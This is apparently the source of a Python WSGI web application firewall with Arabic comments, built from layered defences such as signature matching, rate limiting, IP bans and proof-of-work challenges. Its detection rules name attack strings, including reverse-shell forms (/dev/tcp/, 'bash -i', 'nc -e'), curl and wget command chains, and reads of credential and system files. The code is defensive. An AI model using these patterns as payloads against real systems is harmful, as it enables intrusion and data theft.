#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
البعد القاطع – الاعتدال  |  Al-Bu'd Al-Qati' – Al-I'tidal
=========================================================

نظام حماية متعدد الطبقات لتطبيقات الويب (WSGI)، بايثون خالص بدون أي مكتبات خارجية.
Layered defense for WSGI web apps. Pure Python standard library.

"البعد القاطع"  = حدٌّ حاسم لا يُتجاوز: الهجمات الواضحة تُرفض فورًا.
"الاعتدال"      = ردٌّ متناسب: الإشارات الضعيفة تُراكَم وتتلاشى مع الوقت،
                  فلا يُعاقَب المستخدم الشرعي على التباس عابر.

الطبقات (بترتيب التنفيذ):
  L0  قائمة السماح + استخراج IP حقيقي خلف الوكلاء الموثوقين
  L1  فحص سلامة الطلب (طرق، أحجام، Host، تهريب الطلبات، بايت صفري)
  L2  مصائد (Honeypots) لمسارات يمسحها الماسحات
  L3  تحديد المعدل (Token Bucket) مع تشديد تلقائي
  L4  محرك توقيعات WAF بعد تطبيع عميق (فك ترميز متعدد، Unicode، تعليقات SQL)
  L5  سمعة IP: نقاط تتلاشى + حظر متصاعد (5د / 30د / 2س / 24س)
  L6  تحدي إثبات العمل (Proof-of-Work) بدل الحظر المباشر لحالات الشك
  L7  وضع "تحت الهجوم" التكيفي (عتبات أشد عند موجة هجمات)
  L8  رؤوس أمان + إخفاء بصمة الخادم + احتواء الأخطاء (لا تسريب Traceback)
  L9  سجل تدقيق مترابط بالتجزئة (Tamper-evident)
  L10 الإصلاح الذاتي: حارس سلامة الملفات (استعادة + حجر)
  --  محاكي هجوم على موقعك أنت (RedTeam) لقياس الفعالية والإيجابيات الكاذبة
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import io
import ipaddress
import json
import os
import re
import secrets
import shutil
import sys
import threading
import tempfile
import stat
try:
    import fcntl
except ImportError:  # Windows: single-writer only
    fcntl = None
import time
import unicodedata
from collections import deque
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Iterable, Optional
from urllib.parse import parse_qsl, unquote_plus, urlencode, urlsplit

__version__ = "2.0.0"
__all__ = ["Albo3d", "Config", "AuditLog", "IntegrityGuard", "ProofOfWork",
           "RedTeam", "call_wsgi", "scan_text", "normalize"]

UNSAFE_METHODS = ("POST", "PUT", "PATCH", "DELETE")


def _default_secret() -> bytes:
    env = os.environ.get("ALBO3D_SECRET")
    return env.encode() if env else secrets.token_bytes(32)


# ───────────────────────────── الإعدادات ─────────────────────────────
@dataclass
class Config:
    enforce: bool = True                 # False = وضع المراقبة فقط (تعلّم بدون حظر)
    allowed_methods: tuple = ("GET", "HEAD", "POST", "PUT", "PATCH", "DELETE", "OPTIONS")
    allowed_hosts: tuple = ()            # فارغ = أي Host. يُنصح بتحديدها في الإنتاج
    trusted_proxies: tuple = ()          # IPs لوكلاء موثوقين (لقراءة X-Forwarded-For)
    allowlist: tuple = ()                # IPs/CIDR تتجاوز الفحص (مثل مراقبتك الداخلية)
    max_body: int = 1_048_576
    max_url: int = 4096
    max_headers: int = 80
    max_params: int = 200
    rate_capacity: float = 30
    rate_refill: float = 10              # طلب/ثانية
    throttle_score: float = 20           # فوقها: كلفة الطلب أعلى
    challenge_score: float = 40          # فوقها: تحدي إثبات العمل
    block_score: float = 70              # فوقها: حظر
    deny_hit: float = 50                 # طلب واحد بهذا الوزن يُرفض (دون حظر)
    decay_per_min: float = 5             # تلاشي النقاط (الاعتدال)
    ban_seconds: tuple = (300, 1800, 7200, 86400)
    attack_bans_per_min: int = 20        # عدد الحظرات/دقيقة لتفعيل "تحت الهجوم"
    pow_difficulty: int = 4              # خانات hex صفرية
    pow_ttl: int = 120
    honeypots: tuple = ("/.env", "/.git", "/.aws", "/.ssh", "/wp-login.php", "/wp-admin",
                        "/xmlrpc.php", "/phpmyadmin", "/pma", "/admin.php", "/config.php",
                        "/backup.sql", "/server-status", "/actuator", "/vendor/phpunit",
                        "/cgi-bin")
    log_path: str = "albo3d_audit.jsonl"
    secret: bytes = field(default_factory=_default_secret)
    clock: Callable[[], float] = time.time


# ─────────────────────── التطبيع ومحرك التوقيعات (L4) ───────────────────────
_ZERO_WIDTH = re.compile(r"[\u200b-\u200f\u2060\ufeff]")


def _deep_unquote(s: str, rounds: int = 5) -> str:
    for _ in range(rounds):
        d = unquote_plus(s)
        if d == s:
            break
        s = d
    return s


def normalize(s: str) -> str:
    """يوحّد الشكل لإبطال التمويه: ترميز متعدد، HTML entities، Unicode، تعليقات SQL."""
    s = _deep_unquote(s)
    s = html.unescape(s)
    s = unicodedata.normalize("NFKC", s)
    s = _ZERO_WIDTH.sub("", s).replace("\x00", "")
    s = re.sub(r"/\*!\d*(.*?)\*/", r" \1 ", s, flags=re.S)   # تعليقات MySQL التنفيذية
    s = re.sub(r"/\*.*?\*/", " ", s, flags=re.S)
    s = re.sub(r"\s+", " ", s)
    return s.lower()


@dataclass(frozen=True)
class Rule:
    category: str
    name: str
    pattern: "re.Pattern[str]"
    weight: int


def _r(cat: str, name: str, pat: str, w: int) -> Rule:
    return Rule(cat, name, re.compile(pat, re.I | re.S), w)


_CMDS = (r"cat\s+\S|ls(\s+-\w+|\s+/)|whoami|uname|curl\s|wget\s|nc\s|ncat\s|bash\b|"
         r"powershell|rm\s+-|python\s+-c|perl\s+-e|php\s+-r")

RULES = [
    # SQL injection
    _r("sqli", "sqli-union", r"\bunion\b\s*(all\s*)?\bselect\b", 60),
    _r("sqli", "sqli-stacked", r";\s*(drop|delete|update|insert|alter|truncate|exec)\b", 60),
    _r("sqli", "sqli-time", r"\b(sleep|benchmark|pg_sleep)\s*\(|waitfor\s+delay", 60),
    _r("sqli", "sqli-schema", r"information_schema|sqlite_master|pg_catalog|\bxp_cmdshell\b", 60),
    _r("sqli", "sqli-tautology",
       r"['\"\)]\s*(or|and)\s*['\"(]?\s*\w+\s*['\"]?\s*(=|like)\s*['\"(]?\s*\w+", 50),
    _r("sqli", "sqli-ddl", r"\b(insert\s+into|drop\s+(table|database)|delete\s+from)\b", 40),
    _r("sqli", "sqli-comment-tail", r"['\"]\s*(--|#|/\*)", 30),
    _r("sqli", "sqli-select-from", r"\bselect\b.{1,80}\bfrom\b", 15),
    # XSS
    _r("xss", "xss-script", r"<\s*script", 60),
    _r("xss", "xss-handler",
       r"<\s*[a-z][a-z0-9]*[\s/\"'][^>]{0,200}?\bon[a-z]{3,20}\s*=", 60),
    _r("xss", "xss-js-uri", r"javascript\s*:", 40),
    _r("xss", "xss-embed", r"<\s*(iframe|object|embed|applet)\b|<\s*meta\s+http-equiv", 50),
    _r("xss", "xss-dom", r"document\s*\.\s*(cookie|write|location)|window\s*\.\s*location|\beval\s*\(", 30),
    _r("xss", "xss-data-uri", r"data\s*:\s*text/html", 40),
    # Path traversal / file disclosure
    _r("traversal", "traversal-dots", r"\.\.[/\\]", 50),
    _r("traversal", "traversal-files",
       r"/etc/(passwd|shadow|hosts)|/proc/self|boot\.ini|win\.ini|c:\\windows", 60),
    # Command injection
    _r("cmdi", "cmdi-chain", rf"(;|\||&&|\|\||`)\s*({_CMDS})", 60),
    _r("cmdi", "cmdi-subst", r"\$\(\s*(cat|ls|id|whoami|uname|curl|wget|nc|bash|sh)\b", 60),
    _r("cmdi", "cmdi-revshell", r"/dev/tcp/|\bbash\s+-i\b|\bnc\s+-e\b|\$\{ifs\}", 60),
    _r("cmdi", "cmdi-subst-generic", r"\$\([^)]*\)", 20),
    # SSRF
    _r("ssrf", "ssrf-internal",
       r"(https?|gopher|dict|ftp)://(127\.|0\.0\.0\.0|localhost|169\.254\.|10\.|192\.168\.|"
       r"172\.(1[6-9]|2\d|3[01])\.|\[::1\])", 35),
    _r("ssrf", "ssrf-metadata", r"metadata\.google\.internal|169\.254\.169\.254", 60),
    # Template / expression / JNDI
    _r("ssti", "jndi", r"\$\{\s*jndi\s*:", 60),
    _r("ssti", "ssti-pyobj", r"__class__|__mro__|__subclasses__|__globals__|__import__", 60),
    _r("ssti", "ssti-braces", r"\{\{.{0,80}\}\}|\$\{.{0,80}\}", 15),
    # XXE
    _r("xxe", "xxe-entity", r"<!\s*entity\b|<!\s*doctype[^>]*\[", 60),
    _r("xxe", "xxe-system", r"\bsystem\s+[\"']\s*(file|https?|ftp)", 60),
    # Prototype pollution / NoSQL
    _r("nosql", "proto-pollution", r"__proto__", 50),
    _r("nosql", "proto-constructor", r"constructor\s*[\.\[]\s*[\"']?prototype", 30),
    _r("nosql", "nosql-operator", r"\$(ne|gt|lt|gte|lte|regex|where|nin|or|and)\b", 50),
]

SCANNER_UA = re.compile(
    r"sqlmap|nikto|nmap|masscan|acunetix|nessus|wpscan|dirbuster|gobuster|zgrab|havij|"
    r"nuclei|openvas|w3af|metasploit|hydra|feroxbuster", re.I)
BAD_UPLOAD_EXT = re.compile(
    r"\.(php\d?|phtml|phar|jsp|jspx|asp|aspx|cgi|exe|sh|bat|cmd|ps1)(\.|$)", re.I)


def scan_text(text: str, headerlike: bool = False) -> "dict[str, int]":
    """يعيد {اسم_القاعدة: الوزن} لكل قاعدة تطابقت في النص بعد التطبيع."""
    hits: "dict[str, int]" = {}
    if not text:
        return hits
    if headerlike and re.search(r"[\r\n]", _deep_unquote(text)):
        hits["crlf-injection"] = 50
    n = normalize(text)
    for rule in tuple(RULES):
        if rule.pattern.search(n):
            hits[rule.name] = rule.weight
    return hits


# ───────────────────────── السجل المترابط (L9) ─────────────────────────
class AuditLog:
    """سجل JSONL كل سطر فيه تجزئة تشمل تجزئة السطر السابق: أي تعديل يُكتشف."""
    GENESIS = "0" * 64

    def __init__(self, path: str, clock: Callable[[], float] = time.time):
        self.path, self._clock, self._lock = path, clock, threading.Lock()
        self._prev = self._last_hash()

    def _last_hash(self) -> str:
        try:
            last = None
            with open(self.path, "rb") as f:
                for line in f:
                    if line.strip():
                        last = line
            return json.loads(last)["hash"] if last else self.GENESIS
        except FileNotFoundError:
            return self.GENESIS
        except Exception:
            return hashlib.sha256(b"unreadable-log").hexdigest()

    @staticmethod
    def _dump(rec: dict) -> str:
        return json.dumps(rec, sort_keys=True, ensure_ascii=False, separators=(",", ":"))

    def write(self, **event) -> None:
        with self._lock:
            try:
                with open(self.path, "a+b") as f:
                    regular = stat.S_ISREG(os.fstat(f.fileno()).st_mode)
                    if fcntl is not None and regular:
                        fcntl.flock(f.fileno(), fcntl.LOCK_EX)
                    prev = self._prev
                    if regular:
                        # Read the last complete record, from the end, while locked.
                        pos = f.seek(0, os.SEEK_END)
                        tail = b""
                        while pos > 0:
                            size = min(4096, pos)
                            pos -= size
                            f.seek(pos)
                            tail = f.read(size) + tail
                            if b"\n" in tail.rstrip(b"\n"):
                                break
                        prev = json.loads(tail.strip().splitlines()[-1])["hash"] if tail.strip() else self.GENESIS
                    rec = {**event, "ts": round(self._clock(), 3), "prev": prev}
                    rec["hash"] = hashlib.sha256((prev + self._dump(rec)).encode()).hexdigest()
                    f.write((self._dump(rec) + "\n").encode())
                    f.flush()
                    self._prev = rec["hash"]
            except (OSError, ValueError, KeyError, TypeError):
                return  # no chain advance on failure

    @classmethod
    def verify(cls, path: str) -> "tuple[bool, Optional[int]]":
        """(سليم؟، رقم أول سطر مشبوه). ملاحظة: حذف ذيل السجل لا تكشفه السلسلة وحدها؛
        خزّن آخر تجزئة خارج الخادم دوريًا."""
        prev = cls.GENESIS
        with open(path, "r", encoding="utf-8") as f:
            for n, line in enumerate(f, 1):
                if not line.strip():
                    continue
                try:
                    rec = json.loads(line)
                    h = rec.pop("hash")
                except Exception:
                    return False, n
                if rec.get("prev") != prev:
                    return False, n
                if hashlib.sha256((prev + cls._dump(rec)).encode()).hexdigest() != h:
                    return False, n
                prev = h
        return True, None


# ───────────────────── سمعة IP والحظر المتصاعد (L5, L7) ─────────────────────
class Reputation:
    def __init__(self, cfg: Config):
        self.cfg, self._lock = cfg, threading.RLock()
        self._score: "dict[str, tuple[float, float]]" = {}
        self._bans: "dict[str, float]" = {}
        self._strikes: "dict[str, tuple[int, float]]" = {}
        self._recent_bans: "deque[float]" = deque()

    def _decayed(self, ip: str, now: float) -> float:
        s, t = self._score.get(ip, (0.0, now))
        # t قد يقع في المستقبل (بعد الحظر): التلاشي يبدأ عند انتهاء الحظر لا أثناءه
        return max(0.0, s - max(0.0, now - t) * self.cfg.decay_per_min / 60.0)

    def score(self, ip: str) -> float:
        with self._lock:
            return self._decayed(ip, self.cfg.clock())

    def add(self, ip: str, pts: float) -> float:
        with self._lock:
            now = self.cfg.clock()
            s = self._decayed(ip, now) + pts
            self._score[ip] = (s, now)
            if len(self._score) > 50_000:
                self._prune(now)
            return s

    def scale(self, ip: str, factor: float) -> float:
        with self._lock:
            now = self.cfg.clock()
            s = self._decayed(ip, now) * factor
            self._score[ip] = (s, now)
            return s

    def banned_for(self, ip: str) -> float:
        with self._lock:
            until = self._bans.get(ip)
            if until is None:
                return 0.0
            rem = until - self.cfg.clock()
            if rem <= 0:
                del self._bans[ip]
                return 0.0
            return rem

    def ban(self, ip: str) -> float:
        with self._lock:
            now = self.cfg.clock()
            n, last = self._strikes.get(ip, (0, now))
            if now - last > 2 * 86400:
                n = 0
            n += 1
            self._strikes[ip] = (n, now)
            dur = self.cfg.ban_seconds[min(n - 1, len(self.cfg.ban_seconds) - 1)]
            self._bans[ip] = now + dur
            # بعد انتهاء الحظر يبقى تحت المراقبة (مستوى التحدي) ثم يتلاشى تدريجيًا
            self._score[ip] = (self.cfg.challenge_score + 10, now + dur)
            self._recent_bans.append(now)
            return dur

    def under_attack(self) -> bool:
        with self._lock:
            now = self.cfg.clock()
            while self._recent_bans and now - self._recent_bans[0] > 60:
                self._recent_bans.popleft()
            return len(self._recent_bans) >= self.cfg.attack_bans_per_min

    def _prune(self, now: float) -> None:
        for ip in [k for k in self._score if self._decayed(k, now) <= 0.5]:
            self._score.pop(ip, None)


class RateLimiter:
    def __init__(self, cfg: Config):
        self.cfg, self._lock = cfg, threading.Lock()
        self._b: "dict[str, tuple[float, float]]" = {}

    def take(self, ip: str, cost: float = 1.0, factor: float = 1.0) -> bool:
        with self._lock:
            now = self.cfg.clock()
            cap, refill = self.cfg.rate_capacity * factor, self.cfg.rate_refill * factor
            tokens, last = self._b.get(ip, (cap, now))
            tokens = min(cap, tokens + max(0, now - last) * refill)
            ok = tokens >= cost
            if ok:
                tokens -= cost
            self._b[ip] = (tokens, max(now, last))
            if len(self._b) > 50_000:
                self._b = {k: v for k, v in self._b.items() if now - v[1] < 600}
            return ok


# ───────────────────────── إثبات العمل (L6) ─────────────────────────
class ProofOfWork:
    """تحدٍّ بلا حالة على الخادم: توقيع HMAC مربوط بالـIP. العميل يبحث عن عدّاد يجعل
    sha256(challenge:counter) يبدأ بأصفار. كلفة ضئيلة لإنسان، باهظة لقطيع بوتات."""

    def __init__(self, cfg: Config):
        self.cfg, self._used, self._lock = cfg, {}, threading.Lock()

    def _sig(self, ip: str, ts: int, nonce: str) -> str:
        return hmac.new(self.cfg.secret, f"{ip}|{ts}|{nonce}".encode(), "sha256").hexdigest()[:20]

    def issue(self, ip: str) -> str:
        ts, nonce = int(self.cfg.clock()), secrets.token_hex(6)
        return f"{ts}.{nonce}.{self._sig(ip, ts, nonce)}"

    @staticmethod
    def solve(challenge: str, difficulty: int, limit: int = 50_000_000) -> int:
        prefix = "0" * difficulty
        for i in range(limit):
            if hashlib.sha256(f"{challenge}:{i}".encode()).hexdigest().startswith(prefix):
                return i
        raise RuntimeError("no solution")

    def verify(self, ip: str, challenge: str, solution: str, difficulty: int) -> bool:
        if not isinstance(challenge, str) or not isinstance(solution, str) or not re.fullmatch(r"[0-9]{1,16}\.[0-9a-f]{12}\.[0-9a-f]{20}", challenge) or not re.fullmatch(r"[0-9]{1,16}", solution):
            return False
        try:
            ts_s, nonce, sig = challenge.split(".")
            ts = int(ts_s)
            counter = int(solution)
        except (ValueError, AttributeError):
            return False
        if not hmac.compare_digest(sig, self._sig(ip, ts, nonce)):
            return False
        now = self.cfg.clock()
        if now - ts > self.cfg.pow_ttl or ts - now > 5:
            return False
        digest = hashlib.sha256(f"{challenge}:{counter}".encode()).hexdigest()
        if not digest.startswith("0" * difficulty):
            return False
        with self._lock:
            if challenge in self._used:
                return False
            self._used[challenge] = now + self.cfg.pow_ttl
            for k in [k for k, v in self._used.items() if v < now]:
                del self._used[k]
        return True


# ───────────────────────── رؤوس الأمان (L8) ─────────────────────────
SECURITY_HEADERS = {
    "Strict-Transport-Security": "max-age=63072000; includeSubDomains; preload",
    "Content-Security-Policy": ("default-src 'self'; script-src 'self'; style-src 'self'; "
                                "img-src 'self' data:; object-src 'none'; base-uri 'none'; "
                                "frame-ancestors 'none'; form-action 'self'"),
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "Referrer-Policy": "no-referrer",
    "Permissions-Policy": "geolocation=(), camera=(), microphone=(), payment=()",
    "Cross-Origin-Opener-Policy": "same-origin",
    "Cross-Origin-Resource-Policy": "same-origin",
}
_REASONS = {200: "OK", 400: "Bad Request", 403: "Forbidden", 405: "Method Not Allowed",
            413: "Payload Too Large", 414: "URI Too Long", 429: "Too Many Requests",
            431: "Request Header Fields Too Large", 500: "Internal Server Error", 503: "Service Unavailable"}


# ───────────────────────── الجدار الرئيسي ─────────────────────────
class Albo3d:
    """غلّف تطبيق WSGI:  app = Albo3d(app, Config(allowed_hosts=("example.com",)))"""

    def __init__(self, app, cfg: Optional[Config] = None):
        self.app, self.cfg = app, cfg or Config()
        self.audit = AuditLog(self.cfg.log_path, self.cfg.clock)
        self.rep = Reputation(self.cfg)
        self.bucket = RateLimiter(self.cfg)
        self.pow = ProofOfWork(self.cfg)
        self._nets = [ipaddress.ip_network(a, strict=False) for a in self.cfg.allowlist]
        self._honey = tuple(h.lower() for h in self.cfg.honeypots)
        self.extra_scanners: list[Callable] = []

    # ---- أدوات مساعدة ----
    def _client_ip(self, environ) -> str:
        remote = environ.get("REMOTE_ADDR", "0.0.0.0")
        xff = environ.get("HTTP_X_FORWARDED_FOR")
        if xff and remote in self.cfg.trusted_proxies:
            for part in reversed([p.strip() for p in xff.split(",")]):
                if part in self.cfg.trusted_proxies:
                    continue
                try:
                    ipaddress.ip_address(part)
                    return part
                except ValueError:
                    break
        return remote

    def _allowlisted(self, ip: str) -> bool:
        try:
            addr = ipaddress.ip_address(ip)
        except ValueError:
            return False
        return any(addr in n for n in self._nets)

    def _harden(self, headers):
        out = [(k, v) for k, v in headers if k.lower() not in ("server", "x-powered-by")]
        have = {k.lower() for k, _ in out}
        out += [(k, v) for k, v in SECURITY_HEADERS.items() if k.lower() not in have]
        return out

    def _respond(self, start_response, code: int, payload: dict, extra=()):
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        headers = [("Content-Type", "application/json; charset=utf-8"),
                   ("Content-Length", str(len(body))), ("Cache-Control", "no-store")] + list(extra)
        start_response(f"{code} {_REASONS.get(code, 'Error')}", self._harden(headers))
        return [body]

    @staticmethod
    def _path(environ) -> str:
        return (environ.get("PATH_INFO") or "/")

    # ---- L1: سلامة الطلب ----
    def _sanity(self, environ) -> "Optional[tuple[int, str, int]]":
        cfg = self.cfg
        if environ.get("REQUEST_METHOD", "GET").upper() not in cfg.allowed_methods:
            return 405, "method-not-allowed", 20
        qs = environ.get("QUERY_STRING", "")
        uri = environ.get("REQUEST_URI") or environ.get("RAW_URI") or (self._path(environ) + qs)
        if len(uri) > cfg.max_url:
            return 414, "url-too-long", 20
        if sum(1 for k in environ if k.startswith("HTTP_")) > cfg.max_headers:
            return 431, "too-many-headers", 20
        if "\x00" in _deep_unquote(uri):
            return 400, "null-byte", 60
        if cfg.allowed_hosts:
            host = environ.get("HTTP_HOST", "").split(":")[0].lower()
            if host not in {h.lower() for h in cfg.allowed_hosts}:
                return 400, "bad-host", 30
        cl = environ.get("CONTENT_LENGTH")
        if environ.get("HTTP_TRANSFER_ENCODING") and cl not in (None, ""):
            return 400, "request-smuggling", 80
        if environ.get("HTTP_TRANSFER_ENCODING") and not environ.get("wsgi.input_terminated"):
            return 400, "untrusted-transfer-encoding", 80
        if cl not in (None, ""):
            if not re.fullmatch(r"[0-9]{1,16}", cl):
                return 400, "bad-content-length", 30
            n = int(cl)
            if n < 0:
                return 400, "bad-content-length", 30
            if n > cfg.max_body:
                return 413, "body-too-large", 20
        return None

    def _is_honeypot(self, path: str) -> bool:
        p = _deep_unquote(path).lower()
        return any(p == h or p.startswith(h + "/") or p.startswith(h + ".") for h in self._honey)

    # ---- قراءة الجسم وفحصه ----
    def _read_body(self, environ) -> "tuple[bytes, bool]":
        inp = environ.get("wsgi.input")
        cl = environ.get("CONTENT_LENGTH")
        body = b""
        if cl not in (None, ""):
            n = int(cl)
            body = inp.read(n) if (inp and n > 0) else b""
            if len(body) != n:
                raise ValueError("incomplete body")
        elif environ.get("wsgi.input_terminated") and inp:
            chunks, total = [], 0
            while True:
                c = inp.read(8192)
                if not c:
                    break
                total += len(c)
                if total > self.cfg.max_body:
                    return b"", True
                chunks.append(c)
            body = b"".join(chunks)
        if body or cl not in (None, "") or environ.get("wsgi.input_terminated"):
            environ["wsgi.input"] = io.BytesIO(body)
            environ["CONTENT_LENGTH"] = str(len(body))
            environ.pop("HTTP_TRANSFER_ENCODING", None)
        return body, False

    def _scan(self, environ, body: bytes) -> "dict[str, int]":
        cfg, hits = self.cfg, {}

        def feed(text: str, headerlike: bool = False):
            for name, w in scan_text(text, headerlike).items():
                hits[name] = max(hits.get(name, 0), w)

        path = self._path(environ)
        feed(path, True)
        raw = environ.get("REQUEST_URI") or environ.get("RAW_URI") or ""
        if raw:
            feed(raw, True)
        qs = environ.get("QUERY_STRING", "")
        try:
            pairs = parse_qsl(qs, keep_blank_values=True, max_num_fields=cfg.max_params)
        except ValueError:
            hits["too-many-params"], pairs = 40, []
        feed(qs)
        for k, v in pairs:
            feed(k)
            feed(v)
        for key in ("HTTP_USER_AGENT", "HTTP_REFERER", "HTTP_COOKIE", "HTTP_X_FORWARDED_HOST",
                    "HTTP_ORIGIN", "HTTP_ACCEPT_LANGUAGE", "HTTP_HOST", "HTTP_X_FORWARDED_FOR"):
            v = environ.get(key)
            if v:
                feed(v, True)
        if SCANNER_UA.search(environ.get("HTTP_USER_AGENT", "")):
            hits["scanner-ua"] = 60

        # CSRF عبر فحص Origin (بدون حالة)
        method = environ.get("REQUEST_METHOD", "GET").upper()
        origin = environ.get("HTTP_ORIGIN")
        if method in UNSAFE_METHODS and origin:
            def origin_key(value):
                try:
                    u = urlsplit(value)
                    if u.scheme not in ("http", "https") or not u.hostname or u.username is not None or u.password is not None or u.path or u.query or u.fragment:
                        return None
                    return (u.scheme, u.hostname.lower(), u.port or (443 if u.scheme == "https" else 80))
                except ValueError:
                    return None
            expected = origin_key(environ.get("wsgi.url_scheme", "http") + "://" + environ.get("HTTP_HOST", ""))
            if expected is None or origin_key(origin) != expected:
                hits["csrf-origin-mismatch"] = 50

        if body:
            self._scan_body(environ, body, feed, hits)
        return hits

    def _scan_body(self, environ, body: bytes, feed, hits) -> None:
        content_type = environ.get("CONTENT_TYPE") or ""
        ct = content_type.lower()
        text = body.decode("utf-8", "replace")
        if "json" in ct:
            try:
                self._walk_json(json.loads(text), feed, 0)
            except (ValueError, RecursionError):
                hits["bad-json"] = 50
            feed(text)
        elif "x-www-form-urlencoded" in ct:
            try:
                for k, v in parse_qsl(text, keep_blank_values=True, max_num_fields=self.cfg.max_params):
                    feed(k)
                    feed(v)
            except ValueError:
                hits["too-many-params"] = 40
            feed(text)
        elif "multipart/" in ct:
            m = re.search(r'boundary\s*=\s*(?:"([^"]+)"|([^;\s]+))', content_type, re.I)
            if not m:
                hits["bad-multipart"] = 30
                return
            boundary = m.group(1) or m.group(2)
            if not 1 <= len(boundary) <= 70 or not boundary.isascii():
                hits["bad-multipart"] = 50
                return
            sep = b"--" + boundary.encode()
            for part in body.split(sep):
                head, _, content = part.partition(b"\r\n\r\n")
                head_s = head.decode("utf-8", "replace")
                fn = re.search(r'filename="([^"]*)"', head_s)
                if fn:
                    name = _deep_unquote(fn.group(1))
                    feed(name, True)
                    if BAD_UPLOAD_EXT.search(name):
                        hits["bad-upload-ext"] = 60
                else:
                    feed(content.decode("utf-8", "replace"))
        elif not any(t in ct for t in ("image/", "audio/", "video/", "octet-stream", "pdf", "zip")):
            feed(text)

    def _walk_json(self, node, feed, depth: int) -> None:
        if depth > 20:
            raise ValueError("JSON nesting exceeds limit")
        if isinstance(node, dict):
            for k, v in node.items():
                feed(str(k))
                self._walk_json(v, feed, depth + 1)
        elif isinstance(node, list):
            for v in node:
                self._walk_json(v, feed, depth + 1)
        elif isinstance(node, str):
            feed(node)

    # ---- الحكم ----
    def _log(self, event: str, ip: str, incident: str, environ, **kw) -> None:
        self.audit.write(event=event, ip=ip, incident=incident,
                         method=environ.get("REQUEST_METHOD", ""), path=self._path(environ)[:200],
                         enforce=self.cfg.enforce, **kw)

    def _hit(self, ip, incident, environ, start_response, code, reasons, pts, factor, extra=()):
        """رفض فوري (طبقات L1–L3). يعيد الاستجابة، أو None في وضع المراقبة."""
        score = self.rep.add(ip, pts)
        banned = score >= self.cfg.block_score * factor
        self._log("ban" if banned else "deny", ip, incident, environ,
                  code=code, reasons=sorted(reasons), score=round(score, 1))
        if not self.cfg.enforce:
            return None
        if banned:
            dur = self.rep.ban(ip)
            return self._respond(start_response, 403,
                                 {"error": "banned", "incident": incident,
                                  "message": "تم حظر هذا العنوان مؤقتًا"},
                                 [("Retry-After", str(int(dur)))])
        return self._respond(start_response, code,
                             {"error": "rejected", "incident": incident,
                              "message": "تم رفض الطلب بواسطة طبقة الحماية"}, extra)

    def __call__(self, environ, start_response):
        cfg = self.cfg
        ip = self._client_ip(environ)
        incident = secrets.token_hex(5)
        bypass = self._allowlisted(ip)
        if bypass and not self.extra_scanners:
            return self._forward(environ, start_response, ip, incident)

        wait = self.rep.banned_for(ip)
        if wait > 0 and cfg.enforce and not bypass:
            return self._respond(start_response, 403,
                                 {"error": "banned", "incident": incident,
                                  "message": "هذا العنوان محظور مؤقتًا"},
                                 [("Retry-After", str(int(wait) + 1))])
        factor = 0.5 if self.rep.under_attack() else 1.0

        bad = self._sanity(environ)
        if bad:
            code, reason, pts = bad
            r = self._hit(ip, incident, environ, start_response, code, [reason], pts, factor)
            if r is not None:
                return r

        if not bypass and self._is_honeypot(self._path(environ)):
            r = self._hit(ip, incident, environ, start_response, 403, ["honeypot"], 100, factor)
            if r is not None:
                return r

        cost = 1 + (4 if self.rep.score(ip) >= cfg.throttle_score * factor else 0)
        if not bypass and not self.bucket.take(ip, cost, factor):
            r = self._hit(ip, incident, environ, start_response, 429, ["rate-limit"], 10, factor,
                          [("Retry-After", "2")])
            if r is not None:
                return r

        if not cfg.enforce and (bad or (environ.get("wsgi.input_terminated") and not environ.get("CONTENT_LENGTH"))):
            # A monitor must not parse malformed framing or consume a huge body.
            return self._forward(environ, start_response, ip, incident)
        try:
            body, too_big = self._read_body(environ)
        except (ValueError, OSError):
            if not cfg.enforce:
                return self._forward(environ, start_response, ip, incident)
            return self._hit(ip, incident, environ, start_response, 400,
                             ["invalid-body"], 50, factor)
        if too_big:
            r = self._hit(ip, incident, environ, start_response, 413, ["body-too-large"], 20, factor)
            if r is not None:
                return r

        # تحدي إثبات العمل: إن حُلّ قبل التقييم تُخفَّض النقاط إلى النصف
        solved = False
        chal, sol = environ.get("HTTP_X_ALBO3D_CHALLENGE"), environ.get("HTTP_X_ALBO3D_SOLUTION")
        if chal and sol is not None and self.rep.score(ip) >= cfg.challenge_score * factor:
            diff = cfg.pow_difficulty + (1 if factor < 1 else 0)
            if self.pow.verify(ip, chal, sol, diff):
                self.rep.scale(ip, 0.5)
                solved = True

        # Trusted monitoring addresses bypass generic WAF, never the configured
        # application-specific authentication and decoy checks.
        hits = {} if bypass else self._scan(environ, body)
        try:
            for scanner in tuple(self.extra_scanners):
                for name, weight in scanner(environ, body).items():
                    hits[name] = max(hits.get(name, 0), weight)
        except Exception as exc:
            self.audit.write(event="scanner-error", incident=incident, error=type(exc).__name__)
            if cfg.enforce:
                return self._respond(start_response, 503, {"error": "security-unavailable", "incident": incident})
        if bypass and not hits:
            return self._forward(environ, start_response, ip, incident)
        pts = min(200, sum(hits.values()))
        score = self.rep.add(ip, pts) if pts else self.rep.score(ip)
        reasons = sorted(hits)
        banned = score >= cfg.block_score * factor
        deny = pts >= cfg.deny_hit * factor or any(k.startswith(("sig-", "honeytoken:")) for k in hits)
        banned = banned or any(k.startswith("honeytoken:") for k in hits)

        if banned or deny:
            self._log("ban" if banned else "deny", ip, incident, environ,
                      reasons=reasons, score=round(score, 1), points=pts)
            if cfg.enforce:
                if banned:
                    dur = self.rep.ban(ip)
                    return self._respond(start_response, 403,
                                         {"error": "banned", "incident": incident,
                                          "message": "تم حظر هذا العنوان مؤقتًا"},
                                         [("Retry-After", str(int(dur)))])
                return self._respond(start_response, 403,
                                     {"error": "rejected", "incident": incident,
                                      "message": "تم رفض الطلب بواسطة طبقة الحماية"})
        elif pts:
            self._log("flag", ip, incident, environ, reasons=reasons, score=round(score, 1), points=pts)

        if score >= cfg.challenge_score * factor and not solved:
            diff = cfg.pow_difficulty + (1 if factor < 1 else 0)
            self._log("challenge", ip, incident, environ, score=round(score, 1))
            if cfg.enforce:
                ch = self.pow.issue(ip)
                return self._respond(
                    start_response, 429,
                    {"error": "challenge", "incident": incident, "challenge": ch, "difficulty": diff,
                     "message": "أثبت أنك لست آلة: أرسل X-Albo3d-Challenge و X-Albo3d-Solution",
                     "hint": "sha256(challenge:counter) يجب أن يبدأ بأصفار بعدد difficulty"},
                    [("Retry-After", "1"), ("X-Albo3d-Challenge", ch)])
        return self._forward(environ, start_response, ip, incident)

